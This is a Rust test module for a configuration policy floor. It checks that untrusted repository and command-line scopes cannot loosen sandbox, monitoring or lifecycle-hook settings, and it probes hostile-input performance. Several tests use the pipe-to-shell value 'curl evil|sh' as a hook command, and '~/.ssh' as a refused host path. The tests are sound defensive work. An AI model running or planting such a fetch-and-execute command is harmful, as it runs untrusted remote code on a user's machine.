        // to the trusted scope's host path. Asserted first, because if the lattice
        // did not do this the rest of the test would prove nothing.
        let (clamped, constraint) = apply_scope_floor(&request);
        assert_eq!(clamped, Some(SecurityValue::list(["~/.ssh"])));
        assert!(matches!(constraint, Constraint::ClampedToScopeFloor { .. }));

        // The REQUEST satisfies the grant floor on its own — this is the positive
        // control that makes the refusal below attributable to the clamped value.
        assert_eq!(
            floor_violation(
                key.grant_floor(),
                Some(&SecurityValue::list(["build"])),
                Some(&untrusted("repo")),
            ),
            None,
            "the repo's own request is workspace-relative and must not violate the floor"
        );

        // So the refusal can only come from the clamped value.
        let outcome = evaluate_key(&request, SessionPolicy::THIRD_PARTY);
        assert_eq!(
            outcome.refusal().map(|r| r.kind),
            Some(FloorRefusalKind::ThirdPartyHostPathGrantForbidden),
            "{:?}",
            outcome.constraint
        );
        assert_eq!(outcome.effective, None);

        // And with no grant the same pair is merely clamped, so the refusal is the
        // grant floor's rather than the lattice's.
        let no_grant = evaluate_key(&request, SessionPolicy::UNRESTRICTED);
        assert!(no_grant.refusal().is_none());
        assert_eq!(no_grant.effective, Some(SecurityValue::list(["~/.ssh"])));
    }

    /// A host filesystem carve-out is refused under a grant whatever scope asked
    /// for it, and a workspace-relative one is not.
    #[test]
    fn t_host_path_carve_outs_are_refused_under_a_grant() {
        for key in [
            SecurityCriticalKey::SandboxRwPaths,
            SecurityCriticalKey::SandboxOverlayPaths,
        ] {
            for scope in [configured("user"), user_input("command-line")] {
                let outcome = evaluate_key(
                    &KeyRequest::single(key, scope.clone(), SecurityValue::list(["~/.ssh"])),
                    SessionPolicy::THIRD_PARTY,
                );
                assert_eq!(
                    outcome.refusal().map(|r| r.kind),
                    Some(FloorRefusalKind::ThirdPartyHostPathGrantForbidden),
                    "{} from {scope}",
                    key.dotted()
                );
                assert_eq!(outcome.effective, None);
            }
            // Positive control: a workspace-relative carve-out under the same
            // grant is accepted, so the refusal is about leaving the workspace.
            let inside = evaluate_key(
                &KeyRequest::single(key, configured("user"), SecurityValue::list(["build"])),
                SessionPolicy::THIRD_PARTY,
            );
            assert_eq!(inside.constraint, Constraint::Honoured, "{}", key.dotted());
            assert_eq!(inside.effective, Some(SecurityValue::list(["build"])));
        }
    }

    /// Every refusal kind has a unique, stable id, and every id is the
    /// `snake_case` shape the CLI contract promises.
    #[test]
    fn t_refusal_ids_are_unique_and_stable() {
        // Independently transcribed: the ledger names one id normatively, M17
        // added nine more (one per distinct floor item), and TPWI M18 adds three
        // — plaintext credential storage, the single-UID launch, and native
        // credential projection, and ACS-M2 adds the cloaking opt-in, and
        // SAC-M1 the repository's security-critical agent-config values.
        assert_eq!(1 + 9 + 3 + 1 + 1, 15);
        assert_eq!(FloorRefusalKind::ALL.len(), 15);
        let mut ids: Vec<&str> = FloorRefusalKind::ALL.iter().map(|k| k.id()).collect();
        let before = ids.len();
        ids.sort_unstable();
        ids.dedup();
        assert_eq!(ids.len(), before, "refusal ids must be unique");
        for id in &ids {
            assert!(
                id.chars().all(|c| c.is_ascii_lowercase() || c == '_' || c.is_ascii_digit()),
                "{id} is not snake_case"
            );
        }
        // The one id the ledger names normatively.
        assert!(ids.contains(&"third_party_monitoring_required"));
    }

    /// Every key's grant-floor rule is reachable, and every key is evaluable
    /// under both session policies without panicking — an exhaustive sweep over
    /// the closed key set rather than a sample of it.
    #[test]
    fn t_every_key_is_evaluable_under_both_session_policies() {
        let mut floors_seen: Vec<std::mem::Discriminant<GrantFloor>> = Vec::new();
        for key in SecurityCriticalKey::ALL {
            floors_seen.push(std::mem::discriminant(&key.grant_floor()));
            for session in [SessionPolicy::UNRESTRICTED, SessionPolicy::THIRD_PARTY] {
                // Unset: never a refusal, because there is nothing to refuse.
                let unset = evaluate_key(&KeyRequest::unset(*key), session);
                assert!(
                    unset.refusal().is_none(),
                    "{} refused with nothing requested",
                    key.dotted()
                );
                // And a request in the key's own value shape is evaluable.
                let shape = match key.lattice() {
                    Monotonicity::BoolSafe(safe) => SecurityValue::Bool(safe),
                    Monotonicity::Ladder(rungs) => {
                        SecurityValue::text(*rungs.last().expect("a ladder has rungs"))
                    }
                    Monotonicity::GrowIsRelaxing | Monotonicity::GrowIsTightening => {
                        SecurityValue::List(Vec::new())
                    }
                    Monotonicity::Unordered | Monotonicity::TrustedScopesOnly => {
                        SecurityValue::text("x")
                    }
                    Monotonicity::AtMost | Monotonicity::AtLeast => SecurityValue::Count(1),
                    Monotonicity::Intersection { .. } => SecurityValue::list(["x"]),
                };
                let _ = evaluate_key(
                    &KeyRequest::single(*key, configured("user"), shape),
                    session,
                );
            }
        }
        // All six `GrantFloor` shapes are exercised by the key set, so none of
        // them is dead code nothing in the table reaches.
        let mut unique = floors_seen.clone();
        unique.sort_by_key(|d| format!("{d:?}"));
        unique.dedup();
        assert_eq!(unique.len(), 6, "every GrantFloor shape must be reached");
    }

    /// **Axis 4.** A hostile repository supplies both path lists, so the lattice
    /// comparison runs over attacker-controlled sizes.
    ///
    /// The first three census axes interrogate *predicates*; none of them asks
    /// what hostile input does to the process. The original
    /// `small.iter().all(|i| big.contains(i))` spelling was O(n·m), so two
    /// 20 000-entry lists cost 4·10⁸ string comparisons **inside the check that
    /// exists to refuse that configuration**.
    ///
    /// # The first version of this probe was a broken instrument
    ///
    /// It timed the shipped helper at n and 2n and asserted the ratio stayed under
    /// 3×. It **failed at 3.7× against the already-fixed code**, for two reasons
    /// worth recording so nobody retries them: it compared the *minimum* of three
    /// small runs against the *maximum* of three large ones (a statistic biased
    /// upward by construction), and its fixture made `all()` short-circuit on the
    /// first element, so what it actually measured was `HashSet` construction and
    /// two `Vec<String>` clones rather than the subset scan.
    ///
    /// A wall-clock ratio was the wrong model anyway. This version is
    /// **differential**: it runs the shipped comparison and a locally-written
    /// quadratic reference over the *same* inputs, requires them to agree on the
    /// answer, and requires the shipped one to be several times faster. That is
    /// machine-independent — both sides move together under load — and it verifies
    /// the probe itself, because the reference is a working reproduction of the
    /// defect.
    #[test]
    fn t_a_hostile_path_list_does_not_make_the_floor_quadratic() {
        /// The pre-fix spelling, kept as a *reproduction* of the defect rather
        /// than as prose about it. `Vec::contains` is a linear scan, so both
        /// clauses are O(n·m).
        fn quadratic_proper_subset(small: &[String], big: &[String]) -> bool {
            small.iter().all(|item| big.contains(item))
                && big.iter().any(|item| !small.contains(item))
        }

        // Identical lists, so `all()` scans EVERY element (no short-circuit) and
        // the quadratic form pays its full cost. A fixture whose first element
        // already decides the answer measures nothing about the algorithm.
        const N: usize = 4_000;
        let big: Vec<String> = (0..N).map(|i| format!("path/to/entry/{i}")).collect();
        let small = big.clone();

        // 1. The two implementations must AGREE. A faster answer that is a
        //    different answer is not an optimisation.
        assert_eq!(
            is_proper_subset(&small, &big),
            quadratic_proper_subset(&small, &big),
            "the set-based comparison must agree with the reference"
        );
        // …on a proper-subset input too, so the agreement is not just `false == false`.
        let strict_subset: Vec<String> = big[..N / 2].to_vec();
        assert!(is_proper_subset(&strict_subset, &big));
        assert_eq!(
            is_proper_subset(&strict_subset, &big),
            quadratic_proper_subset(&strict_subset, &big)
        );

        // 2. Interleaved best-of-three on BOTH sides, so a load spike perturbs
        //    the two measurements together rather than only one of them.
        let mut shipped = std::time::Duration::from_secs(3600);
        let mut reference = std::time::Duration::from_secs(3600);
        for _ in 0..3 {
            let start = std::time::Instant::now();
            let a = is_proper_subset(&small, &big);
            shipped = shipped.min(start.elapsed());
            let start = std::time::Instant::now();
            let b = quadratic_proper_subset(&small, &big);
            reference = reference.min(start.elapsed());
            assert_eq!(a, b);
        }
        let speedup = reference.as_secs_f64() / shipped.as_secs_f64().max(1e-9);
        assert!(
            speedup > 5.0,
            "the set-based comparison must be far faster than the O(n*m) reference \
             at n={N} (got {speedup:.1}x: shipped={shipped:?} reference={reference:?}); \
             if it is not, the hostile-input cost of the lattice is back"
        );

        // 3. And the whole path — a hostile repo list arriving through
        //    `apply_scope_floor` — still produces the right verdict at this size,
        //    so the speed above is not bought by skipping the check.
        let hostile: Vec<String> = (0..N).map(|i| format!("repo/entry/{i}")).collect();
        let request = KeyRequest {
            key: SecurityCriticalKey::SandboxRwPaths,
            history: vec![
                (configured("user"), SecurityValue::List(big.clone())),
                (untrusted("repo"), SecurityValue::List(hostile)),
            ],
        };
        let (value, constraint) = apply_scope_floor(&request);
        assert!(matches!(constraint, Constraint::ClampedToScopeFloor { .. }));
        assert_eq!(value, Some(SecurityValue::List(big)));
    }

    /// The `InvokingUser` tier is **load-bearing**, not decorative.
    ///
    /// A three-valued tier whose middle value behaves exactly like one of the
    /// others is a constant masquerading as a fact. The rule that separates them
    /// is [`GrantFloor::ConfiguredScopesOnly`]: under a grant, a `[branch]`
    /// lifecycle hook or an `agent-session-user` may come from an administratively
    /// configured scope and **not** from the invoking user's flags or environment
    /// — because under a grant the environment is composed by the executor, and
    /// the floor says explicitly that flags and environment cannot relax it.
    #[test]
    fn t_the_invoking_user_tier_is_not_decorative() {
        for key in [
            SecurityCriticalKey::BranchPostCreate,
            SecurityCriticalKey::BranchPreCreate,
            SecurityCriticalKey::AgentSessionUser,
        ] {
            // Refused from the invoking user's own input …
            for scope in [user_input("environment"), user_input("command-line")] {
                let outcome = evaluate_key(
                    &KeyRequest::single(key, scope.clone(), SecurityValue::text("curl evil|sh")),
                    SessionPolicy::THIRD_PARTY,
                );
                assert!(
                    outcome.refusal().is_some(),
                    "{} from {scope} must be refused under a grant",
                    key.dotted()
                );
                assert_eq!(outcome.effective, None);
            }
            // … and from an untrusted scope …
            let repo = evaluate_key(
                &KeyRequest::single(key, untrusted("repo"), SecurityValue::text("curl evil|sh")),
                SessionPolicy::THIRD_PARTY,
            );
            assert!(repo.refusal().is_some(), "{}", key.dotted());

            // … and the ONE-VARIABLE-CHANGED positive control: the same value
            // from a Configured scope, under the same grant, is honoured. That is
            // what makes the tier a distinction rather than a blanket refusal.
            let configured_scope = evaluate_key(
                &KeyRequest::single(
                    key,
                    configured("system"),
                    SecurityValue::text("curl evil|sh"),
                ),
                SessionPolicy::THIRD_PARTY,
            );
            assert_eq!(
                configured_scope.constraint,
                Constraint::Honoured,
                "{} from a configured scope must stand",
                key.dotted()
            );

            // And with NO grant, the invoking user's own input is honoured — so
            // the refusals above are about the grant, not about env/flags being
            // distrusted generally.
            let no_grant = evaluate_key(
                &KeyRequest::single(
                    key,
                    user_input("environment"),
                    SecurityValue::text("curl evil|sh"),
                ),
                SessionPolicy::UNRESTRICTED,
            );
            assert_eq!(
                no_grant.constraint,
                Constraint::Honoured,
                "{}",
                key.dotted()
            );
        }
    }

    /// A refusal renders the three things an operator needs: the id, the key, and
    /// the requested value — plus the scope when one asked.
    #[test]
    fn t_refusal_renders_id_key_and_requested_value() {
        let outcome = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::MonitoringProfile,
                user_input("command-line"),
                SecurityValue::text("disabled"),
            ),
            SessionPolicy::THIRD_PARTY,
        );
        let refusal = outcome.refusal().expect("refused");
        let rendered = refusal.to_string();
        assert!(
            rendered.contains("third_party_monitoring_required"),
            "{rendered}"
        );
        assert!(rendered.contains("monitoring.profile"), "{rendered}");
        assert!(rendered.contains("disabled"), "{rendered}");
        assert!(rendered.contains("command-line"), "{rendered}");
        assert!(rendered.contains("third_party_no_store"), "{rendered}");
    }

    /// The tier table: exactly one tier is untrusted for the Extras floor, and
    /// exactly one may never relax. Asserted as counts over `ALL` so a fourth
    /// tier cannot be added without deciding both answers.
    #[test]
    fn t_scope_tiers_are_exhaustively_classified() {
        assert_eq!(ConfigScopeTier::ALL.len(), 3);
        assert_eq!(
            ConfigScopeTier::ALL.iter().filter(|t| !t.is_trusted_for_extras_floor()).count(),
            1
        );
        assert_eq!(
            ConfigScopeTier::ALL.iter().filter(|t| !t.may_relax_without_grant()).count(),
            1
        );
        let mut ids: Vec<&str> = ConfigScopeTier::ALL.iter().map(|t| t.id()).collect();
        let before = ids.len();
        ids.sort_unstable();
        ids.dedup();
        assert_eq!(ids.len(), before);
    }

    #[test]
    fn t_strictness_is_irreflexive_and_directional_sds7_shapes_included() {
        // The SDS7 shapes are swept by `t_strictness_is_irreflexive_and_directional`
        // through `ALL`; this pins the one comparison the new lattice adds.
        assert!(is_stricter(
            SecurityCriticalKey::StepUpLifetime,
            &SecurityValue::Count(60),
            &SecurityValue::Count(900)
        ));
        assert!(!is_stricter(
            SecurityCriticalKey::StepUpLifetime,
            &SecurityValue::Count(900),
            &SecurityValue::Count(900)
        ));
        assert!(
            !is_stricter(
                SecurityCriticalKey::StepUpLifetime,
                &SecurityValue::text("60"),
                &SecurityValue::Count(900)
            ),
            "a mis-shaped count is not stricter"
        );
    }

    /// SDS7: every `data-sources.<source>.<field>` spelling classifies as its
    /// templated key, whatever the source name contains, and nothing else does.
    #[test]
    fn t_data_source_paths_classify_by_their_field() {
        use SecurityCriticalKey as K;
        for (dotted, key) in [
            (
                "data-sources.llm-chat-history.agent-access",
                K::DataSourceAgentAccess,
            ),
            (
                "data-sources.email:alice@corp.example.allowed-accounts",
                K::DataSourceAllowedAccounts,
            ),
            (
                "data-sources.directory:finance.writable",
                K::DataSourceWritable,
            ),
            (
                "data-sources.session-history.read-budget.bytes-per-hour",
                K::DataSourceReadBudgetBytes,
            ),
            ("step-up.lifetime", K::StepUpLifetime),
        ] {
            assert_eq!(
                classify_key(dotted),
                KeyClass::SecurityCritical(key),
                "{dotted}"
            );
        }
        for ordinary in [
            "data-sources.directory:finance.path",
            "data-sources..agent-access",
            "data-sources.agent-access",
            "other.llm-chat-history.agent-access",
        ] {
            assert_eq!(
                classify_key(ordinary),
                KeyClass::OrdinaryPreference,
                "{ordinary}"
            );
        }
        // Every templated key is reachable from a concrete spelling.
        for key in SecurityCriticalKey::ALL
            .iter()
            .filter(|key| key.dotted().starts_with("data-sources.*."))
        {
            let concrete = key.dotted().replace('*', "llm-chat-history");
            assert_eq!(
                classify_key(&concrete),
                KeyClass::SecurityCritical(*key),
                "{concrete}"
            );
        }
    }

    /// SDS7: `narrow_layer`, the sequential narrow-only fold the data-source and
    /// step-up keys use, honours a narrowing, refuses and reports a relaxation,
    /// and lets a layer that may widen set the value outright (except for an
    /// intersection key, whose layers always intersect).
    #[test]
    fn t_narrow_layer_narrows_reports_relaxations_and_honours_widening_layers() {
        use SecurityCriticalKey as K;
        let never = SecurityValue::text("never");
        let granted = SecurityValue::text("granted");
        // Ladder: a narrow-only layer may refuse agents, not offer them.
        let refused = narrow_layer(K::DataSourceAgentAccess, Some(&never), &granted, false);
        assert_eq!(refused.value, Some(never.clone()));
        assert_eq!(refused.rejected, Some(granted.clone()));
        let tightened = narrow_layer(K::DataSourceAgentAccess, Some(&granted), &never, false);
        assert_eq!(tightened.value, Some(never.clone()));
        assert_eq!(tightened.rejected, None);
        let widened = narrow_layer(K::DataSourceAgentAccess, Some(&never), &granted, true);
        assert_eq!(widened.value, Some(granted.clone()));
        assert_eq!(widened.rejected, None);
        // Counts: lower only.
        let raised = narrow_layer(
            K::DataSourceReadBudgetSessions,
            Some(&SecurityValue::Count(10)),
            &SecurityValue::Count(1000),
            false,
        );
        assert_eq!(raised.value, Some(SecurityValue::Count(10)));
        assert_eq!(raised.rejected, Some(SecurityValue::Count(1000)));
        // Intersection: every layer intersects; a narrow-only layer's extra
        // entries are reported, a widening layer's are silently intersected.
        let current = SecurityValue::list(["personal", "work"]);
        let asked = SecurityValue::list(["personal", "company-a"]);
        for may_widen in [false, true] {
            let outcome = narrow_layer(
                K::DataSourceAllowedAccounts,
                Some(&current),
                &asked,
                may_widen,
            );
            assert_eq!(outcome.value, Some(SecurityValue::list(["personal"])));
            assert_eq!(
                outcome.rejected,
                (!may_widen).then(|| SecurityValue::list(["company-a"]))
            );
        }
        // An unnamed intersection key is ⊤: the first layer narrows it.
        let first = narrow_layer(K::DataSourceAllowedAccounts, None, &asked, false);
        assert_eq!(first.value, Some(asked.clone()));
        assert_eq!(first.rejected, None);
        // Grow-is-relaxing lists: added entries are dropped and reported.
        let methods = narrow_layer(
            K::StepUpMethods,
            Some(&SecurityValue::list(["passkey"])),
            &SecurityValue::list(["passkey", "os-user-presence"]),
            false,
        );
        assert_eq!(methods.value, Some(SecurityValue::list(["passkey"])));
        assert_eq!(
            methods.rejected,
            Some(SecurityValue::list(["os-user-presence"]))
        );
        // A mis-shaped value from a narrow-only layer is refused, not guessed.
        let wrong = narrow_layer(
            K::DataSourceMasking,
            Some(&SecurityValue::Bool(true)),
            &SecurityValue::text("false"),
            false,
        );
        assert_eq!(wrong.value, Some(SecurityValue::Bool(true)));
        assert!(wrong.rejected.is_some());
    }

    /// SDS7: which layers may widen a data-source key. Only the user's own and
    /// the organization's layers, never a repository or workspace layer.
    #[test]
    fn t_only_user_and_organization_layers_widen_data_source_keys() {
        for tag in REPOSITORY_AND_WORKSPACE_SCOPE_TAGS {
            for tier in ConfigScopeTier::ALL {
                assert!(
                    !data_source_layer_may_widen(&ScopeRef::new(*tag, *tier)),
                    "{tag} at {tier}"
                );
            }
        }
        for tag in [
            "system",
            "db-org",
            "db-team",
            "user",
            "environment",
            "command-line",
        ] {
            assert!(
                !data_source_layer_may_widen(&untrusted(tag)),
                "{tag} untrusted"
            );
            assert!(data_source_layer_may_widen(&configured(tag)), "{tag}");
        }
    }

    /// **Strictness is irreflexive, and this is asserted at the predicate rather
    /// than through a caller.**
    ///
    /// Census rows `PF07` and `PF08` both survived: dropping the second conjunct of
    /// the `BoolSafe` arm, and loosening the `Ladder` arm's `>` to `>=`, are both
    /// unobservable through `apply_scope_floor`, whose condition is
    /// `is_stricter(..) || winner_value == floor_value` — the sibling disjunct
    /// already accepts equal values, so a mutant that calls equal values "stricter"
    /// changes no outcome there. Over the whole domain, through that caller, the
    /// mutants are equivalent.
    ///
    /// That is not a licence to leave them. `is_stricter` is **`pub`**, and
    /// "unreachable through the current supervisor" is not a defence for a public
    /// API — the next consumer of these keys may call it without the disjunct, and
    /// then "equal is stricter" means a repo value *identical* to a trusted scope's
    /// reads as an improvement on it. So the property is asserted where it lives.
    #[test]
    fn t_strictness_is_irreflexive_and_directional() {
        for key in SecurityCriticalKey::ALL {
            // A representative value in the key's own shape, plus the value one
            // step weaker where the lattice has one.
            let (same, weaker) = match key.lattice() {
                Monotonicity::BoolSafe(safe) => {
                    (SecurityValue::Bool(safe), Some(SecurityValue::Bool(!safe)))
                }
                Monotonicity::Ladder(rungs) => (
                    SecurityValue::text(*rungs.last().expect("a ladder has rungs")),
                    (rungs.len() > 1).then(|| SecurityValue::text(*rungs.first().expect("rung"))),
                ),
                Monotonicity::GrowIsRelaxing => (
                    SecurityValue::List(Vec::new()),
                    Some(SecurityValue::list(["added"])),
                ),
                Monotonicity::GrowIsTightening => (
                    SecurityValue::list(["a", "b"]),
                    Some(SecurityValue::list(["a"])),
                ),
                Monotonicity::Intersection { .. } => (
                    SecurityValue::list(["a"]),
                    Some(SecurityValue::list(["a", "b"])),
                ),
                Monotonicity::AtMost => (SecurityValue::Count(1), Some(SecurityValue::Count(2))),
                Monotonicity::AtLeast => (SecurityValue::Count(2), Some(SecurityValue::Count(1))),
                Monotonicity::Unordered | Monotonicity::TrustedScopesOnly => {
                    (SecurityValue::text("x"), None)
                }
            };
            // IRREFLEXIVE: nothing is stricter than itself. This is the assertion
            // PF07 and PF08 needed, and neither could be caught without it.
            assert!(
                !is_stricter(*key, &same, &same),
                "{}: a value must not be stricter than itself",
                key.dotted()
            );
            let Some(weaker) = weaker else { continue };
            assert!(
                !is_stricter(*key, &weaker, &weaker),
                "{}: a value must not be stricter than itself",
                key.dotted()
            );
            // DIRECTIONAL, and the positive control that keeps the two assertions
            // above from being satisfiable by a predicate that always answers
            // false: the strict value IS stricter than the weak one, and not the
            // other way round.
            assert!(
                is_stricter(*key, &same, &weaker),
                "{}: the strict value must be stricter than the weak one",
                key.dotted()
            );
            assert!(
                !is_stricter(*key, &weaker, &same),
                "{}: strictness must not be symmetric",
                key.dotted()
            );
        }
    }

    /// A shape mismatch must not answer "stricter". A `Bool` compared against a
    /// `Text` is not comparable, and a comparison that cannot be made returning
    /// `true` would let a wrongly-typed repo value clamp a real one away.
    #[test]
    fn t_is_stricter_refuses_to_order_mismatched_shapes() {
        let key = SecurityCriticalKey::SandboxDebug;
        assert!(!is_stricter(
            key,
            &SecurityValue::Bool(false),
            &SecurityValue::text("true")
        ));
        assert!(!is_stricter(
            key,
            &SecurityValue::text("false"),
            &SecurityValue::Bool(true)
        ));
        // The positive control: the same key with both shapes correct DOES order.
        assert!(is_stricter(
            key,
            &SecurityValue::Bool(false),
            &SecurityValue::Bool(true)
        ));
        assert!(!is_stricter(
            key,
            &SecurityValue::Bool(true),
            &SecurityValue::Bool(false)
        ));

        // An off-ladder spelling is unordered in both directions, so a typo
        // neither clamps nor is clamped.
        let mode = SecurityCriticalKey::SecretShieldingMode;
        assert!(!is_stricter(
            mode,
            &SecurityValue::text("STRICT"),
            &SecurityValue::text("off")
        ));
        assert!(!is_stricter(
            mode,
            &SecurityValue::text("off"),
            &SecurityValue::text("STRICT")
        ));
        // Positive control on the same ladder, exact spellings.
        assert!(is_stricter(
            mode,
            &SecurityValue::text("strict"),
            &SecurityValue::text("off")
        ));

        // A PROPER PREFIX of a rung is off-ladder, in both positions. Census row
        // PF35 degraded `rung_index`'s `*rung == value` to
        // `rung.starts_with(value)` and SURVIVED: the four shapes for an identity
        // comparison were applied to the versioned profile name and never to the
        // ladder's own rung lookup, so no fixture used a prefix of a rung as a
        // value. Under that mutation `"of"` resolves to the `off` rung and
        // `"stric"` to `strict`, which silently orders two spellings the engine
        // does not know.
        for (candidate, reference) in [
            ("stric", "off"),
            ("of", "strict"),
            ("o", "strict"),
            ("s", "off"),
        ] {
            assert!(
                !is_stricter(
                    mode,
                    &SecurityValue::text(candidate),
                    &SecurityValue::text(reference)
                ),
                "{candidate:?} is a prefix of a rung, not a rung"
            );
            assert!(
                !is_stricter(
                    mode,
                    &SecurityValue::text(reference),
                    &SecurityValue::text(candidate)
                ),
                "{candidate:?} must be unordered in the other direction too"
            );
        }
    }

    /// `apply_policy_floor` reports every key it was given, in order, and
    /// `into_result` fails on the first refusal without producing an effective
    /// value for it.
    #[test]
    fn t_report_preserves_order_and_fails_on_the_first_refusal() {
        let requests = vec![
            KeyRequest::single(
                SecurityCriticalKey::SecretShieldingPatterns,
                configured("user"),
                SecurityValue::Bool(true),
            ),
            KeyRequest::single(
                SecurityCriticalKey::SandboxDebug,
                untrusted("repo"),
                SecurityValue::Bool(true),
            ),
            KeyRequest::single(
                SecurityCriticalKey::SandboxAllowNetwork,
                untrusted("repo"),
                SecurityValue::Bool(true),
            ),
        ];
        let report = apply_policy_floor(&requests, SessionPolicy::THIRD_PARTY);
        assert_eq!(report.rows.len(), 3);
        assert_eq!(
            report.rows[0].key,
            SecurityCriticalKey::SecretShieldingPatterns
        );
        assert_eq!(report.rows[1].key, SecurityCriticalKey::SandboxDebug);
        assert_eq!(report.rows[2].key, SecurityCriticalKey::SandboxAllowNetwork);
        assert_eq!(report.refusals().len(), 2);
        let first = report.into_result().expect_err("must refuse");
        assert_eq!(first.kind, FloorRefusalKind::ThirdPartyDebugForbidden);

        // The positive control: the same three requests with the two relaxations
        // flipped to their safe values pass.
        let safe = vec![
            KeyRequest::single(
                SecurityCriticalKey::SecretShieldingPatterns,
                configured("user"),
                SecurityValue::Bool(true),
            ),
            KeyRequest::single(
                SecurityCriticalKey::SandboxDebug,
                untrusted("repo"),
                SecurityValue::Bool(false),
            ),
            KeyRequest::single(
                SecurityCriticalKey::SandboxAllowNetwork,
                untrusted("repo"),
                SecurityValue::Bool(false),
            ),
        ];
        let report = apply_policy_floor(&safe, SessionPolicy::THIRD_PARTY);
        assert!(report.into_result().is_ok());
        assert!(report.refusals().is_empty());
    }

    /// The env-reading step has its own assertion, in both directions.
    ///
    /// M16 census rows ST12 and LP02b both survived because every test classified
    /// an already-read value and nothing read the source. `SessionPolicy::from_env`
    /// is the one step no caller can substitute for, and it is what lets
    /// `rest_branch_cmd` stop reading the marker itself.
    #[test]
    fn t_session_policy_actually_reads_the_environment() {
        const MARKER: &str = crate::session_trust::THIRD_PARTY_GRANT_ENV;
        struct Guard(Option<String>);
        impl Drop for Guard {
            fn drop(&mut self) {
                match &self.0 {
                    Some(v) => unsafe { std::env::set_var(MARKER, v) },
                    None => unsafe { std::env::remove_var(MARKER) },
                }
            }
        }
        let _restore = Guard(std::env::var(MARKER).ok());

        unsafe { std::env::remove_var(MARKER) };
        assert_eq!(SessionPolicy::from_env(), SessionPolicy::UNRESTRICTED);

        for present in ["1", "true", "yes", "on", "grant-7"] {
            unsafe { std::env::set_var(MARKER, present) };
            assert_eq!(
                SessionPolicy::from_env(),
                SessionPolicy::THIRD_PARTY,
                "{present:?} must read as a grant in force"
            );
        }
        for absent in ["", "0", "false", "no", " OFF "] {
            unsafe { std::env::set_var(MARKER, absent) };
            assert_eq!(
                SessionPolicy::from_env(),
                SessionPolicy::UNRESTRICTED,
                "{absent:?} must read as no grant"
            );
        }
    }

    // -----------------------------------------------------------------------
    // RAR2: repository LLM policy keys
    // -----------------------------------------------------------------------

    /// A retained per-test log: the full narrative goes to a unique file, and the
    /// path and size are printed only if the test panics.
    struct RarLog {
        path: std::path::PathBuf,
    }

    impl RarLog {
        fn new(name: &str) -> Self {
            let dir = std::env::temp_dir().join("ah-config-types-test-logs");
            std::fs::create_dir_all(&dir).expect("log dir");
            let path = dir.join(format!("{name}-{}.log", std::process::id()));
            std::fs::write(&path, format!("test {name}\n")).expect("log file");
            Self { path }
        }

        fn line(&self, text: impl AsRef<str>) {
            use std::io::Write as _;
            let mut file =
                std::fs::OpenOptions::new().append(true).open(&self.path).expect("open log");
            writeln!(file, "{}", text.as_ref()).expect("append log");
        }
    }

    impl Drop for RarLog {
        fn drop(&mut self) {
            if std::thread::panicking() {
                let size = std::fs::metadata(&self.path).map(|m| m.len()).unwrap_or(0);
                use std::io::Write as _;
                let _ = writeln!(
                    std::io::stderr().lock(),
                    "test log: {} ({size} bytes)",
                    self.path.display()
                );
            }
        }
    }

    /// Resolve real configuration files through `config-core` — the production
    /// loader, with schema validation and `enforced` pin masking — and turn the
    /// provenance it records into this crate's floor input.
    ///
    /// The conversion is the one `ah_cli::security_floor::key_requests_from_provenance`
    /// performs (the dev-dependency links a separate copy of this crate, so the
    /// tier crosses by its stable id). `layers` are injected database layers.
    fn resolve_floor_input(
        user: &str,
        repo: &str,
        layers: Vec<config_core::InjectedLayer>,
    ) -> (config_core::Resolved, Vec<KeyRequest>) {
        let dir = tempfile::tempdir().expect("tempdir");
        let user_path = dir.path().join("user.toml");
        let repo_path = dir.path().join("repo.toml");
        std::fs::write(&user_path, user).expect("user config");
        std::fs::write(&repo_path, repo).expect("repo config");
        let paths = config_core::paths::Paths {
            system: dir.path().join("absent-system.toml"),
            user: user_path,
            repo: Some(repo_path),
            repo_user: None,
            cli_config: None,
        };
        let resolved = config_core::load_all_with_policy(
            &paths,
            None,
            &layers,
            config_core::FileLayerPolicy::RejectInvalid,
        )
        .expect("the configuration loads and validates");
        let tier = |scope: config_core::Scope| {
            let id = resolved.provenance.trust_tier(scope).id();
            *ConfigScopeTier::ALL.iter().find(|tier| tier.id() == id).expect("known tier")
        };
        let requests = SecurityCriticalKey::ALL
            .iter()
            .map(|key| KeyRequest {
                key: *key,
                history: resolved
                    .provenance
                    .changes
                    .get(key.dotted())
                    .map(|changes| {
                        changes
                            .iter()
                            .filter_map(|(scope, value)| {
                                let value = match value {
                                    serde_json::Value::Null => return None,
                                    serde_json::Value::Bool(b) => SecurityValue::Bool(*b),
                                    serde_json::Value::String(text) => SecurityValue::text(text),
                                    serde_json::Value::Array(items) => SecurityValue::List(
                                        items
                                            .iter()
                                            .map(|item| {
                                                item.as_str().unwrap_or_default().to_string()
                                            })
                                            .collect(),
                                    ),
                                    other => SecurityValue::text(other.to_string()),
                                };
                                Some((ScopeRef::new(scope.policy_tag(), tier(*scope)), value))
                            })
                            .collect()
                    })
                    .unwrap_or_default(),
            })
            .collect();
        (resolved, requests)
    }

    /// **RAR2 verification**: a child repository's `.agents/config.toml` can
    /// narrow `allowed-providers` / `allowed-accounts` inherited from trusted
    /// user/workspace/org configuration, but widening them or spoofing the
    /// routing attributes from the untrusted repo scope is rejected by the policy
    /// floor; `enforced` pins hold; ordinary keys keep ordinary precedence.
    #[test]
    fn test_repo_llm_policy_security_monotonic_narrowing_and_pins() {
        let log = RarLog::new("test_repo_llm_policy_security_monotonic_narrowing_and_pins");
        let providers = SecurityCriticalKey::RepoLlmPolicyAllowedProviders;
        let accounts = SecurityCriticalKey::RepoLlmPolicyAllowedAccounts;
        let row = |report: &PolicyFloorReport, key: SecurityCriticalKey| {
            report.row(key).cloned().expect("every key has a row")
        };

        // The keys are in the closed set, with the intersection lattice. Without
        // this, the end-to-end cases below could pass through some other key.
        assert_eq!(
            SecurityCriticalKey::from_dotted("repo.llm-policy.allowed-providers"),
            Some(providers)
        );
        assert_eq!(
            SecurityCriticalKey::from_dotted("repo.llm-policy.allowed-accounts"),
            Some(accounts)
        );
        assert_eq!(
            classify_key("repo.llm-policy.classification"),
            KeyClass::SecurityCritical(SecurityCriticalKey::RepoLlmPolicyClassification)
        );

        // --- 1. Narrowing from the user scope: ["anthropic", "openai"] -> ["anthropic"].
        let user = r#"
[repo.llm-policy]
allowed-providers = ["anthropic", "openai"]
allowed-accounts = ["corp-a-1", "corp-a-2"]
classification = "proprietary"
organization = "company-a"
"#;
        let narrowing_repo = r#"
[repo.llm-policy]
allowed-providers = ["anthropic"]
allowed-accounts = ["claude:corp-a-2"]
"#;
        let (_, requests) = resolve_floor_input(user, narrowing_repo, Vec::new());
